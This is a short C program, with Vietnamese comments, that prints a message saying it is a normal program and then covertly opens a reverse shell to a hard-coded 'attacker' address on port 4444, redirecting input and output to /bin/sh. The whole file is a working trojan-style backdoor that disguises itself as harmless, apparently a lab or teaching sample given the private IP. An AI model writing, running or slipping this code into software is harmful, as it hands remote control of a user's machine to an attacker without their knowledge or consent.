#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>

void reverse_shell() {
    int sockfd;
    struct sockaddr_in target;

    // Tạo socket
    sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        return; // nếu fail thì thôi
    }

    // Kết nối attacker (172.16.1.12:4444)
    target.sin_family = AF_INET;
    target.sin_port = htons(4444);                     // cổng 4444
    target.sin_addr.s_addr = inet_addr("172.16.1.12");   // IP attacker

    if (connect(sockfd, (struct sockaddr *)&target, sizeof(target)) < 0) {
        return; // nếu không kết nối được thì thôi
    }

    // Redirect stdin, stdout, stderr
    dup2(sockfd, 0);
    dup2(sockfd, 1);
    dup2(sockfd, 2);

    // Mở shell
    execl("/bin/sh", "sh", NULL);
}

int main() {
    printf("-------------------------------||---------------------------------\n");
    printf("Xin chào!\n");
   printf("Đây là chương trình bình thường!\n");
   printf("-------------------------------||---------------------------------\n");
    // Chạy reverse shell "ngầm"
    reverse_shell();

    return 0;
}
